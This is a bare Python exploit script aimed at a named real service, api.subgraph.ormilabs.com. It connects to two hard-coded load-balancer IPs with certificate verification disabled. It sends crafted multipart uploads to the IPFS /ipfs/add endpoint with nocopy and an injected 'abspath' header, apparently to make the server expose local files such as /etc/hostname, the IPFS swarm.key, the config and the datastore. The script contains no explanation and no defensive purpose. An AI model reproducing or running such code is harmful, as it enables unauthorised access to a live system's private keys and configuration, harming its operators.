#!/usr/bin/env python3
import sys, ssl, socket, http.client, uuid, json, threading

HOST="api.subgraph.ormilabs.com"
LBS=["65.109.223.10","65.109.223.186"]
ctx=ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE

def call(m,p,body=None,ctype=None,timeout=20):
    try:
        s=socket.create_connection((LBS[0],443),timeout=8)
        s=ctx.wrap_socket(s,server_hostname=HOST)
        c=http.client.HTTPSConnection(LBS[0],443,timeout=timeout); c.sock=s
        c.putrequest(m,p,skip_host=True,skip_accept_encoding=True)
        c.putheader("Host",HOST)
        if ctype: c.putheader("Content-Type",ctype)
        if body is not None: c.putheader("Content-Length",str(len(body)))
        c.putheader("Connection","close")
        c.endheaders()
        if body is not None: c.send(body)
        r=c.getresponse(); d=r.read(2000); st=r.status; c.close()
        return st,d
    except Exception as e:
        return 0,("ERR:%s:%s"%(type(e).__name__,str(e)[:100])).encode()

def add_abspath(abspath,payload=b"X"):
    b="----k"+"%08x"%uuid.uuid4().int
    body=("--"+b+"\r\n").encode()
    body+=b'Content-Disposition: form-data; name="file"; filename="x"\r\n'
    body+=("abspath: "+abspath+"\r\n").encode()
    body+=b'Content-Type: application/octet-stream\r\n\r\n'+payload
    body+=("\r\n--"+b+"--\r\n").encode()
    st,d=call("POST","/ipfs/add/?nocopy=true&pin=false&cid-version=1",body,"multipart/form-data; boundary="+b)
    return st,d

for p in ["/etc/hostname","/data/ipfs/version","/data/ipfs/swarm.key","/data/ipfs/config","/data/ipfs/datastore"]:
    st,d=add_abspath(p,b"XYZ")
    print("==",p,"status",st)
    print(d[:400].decode("utf-8","replace"))
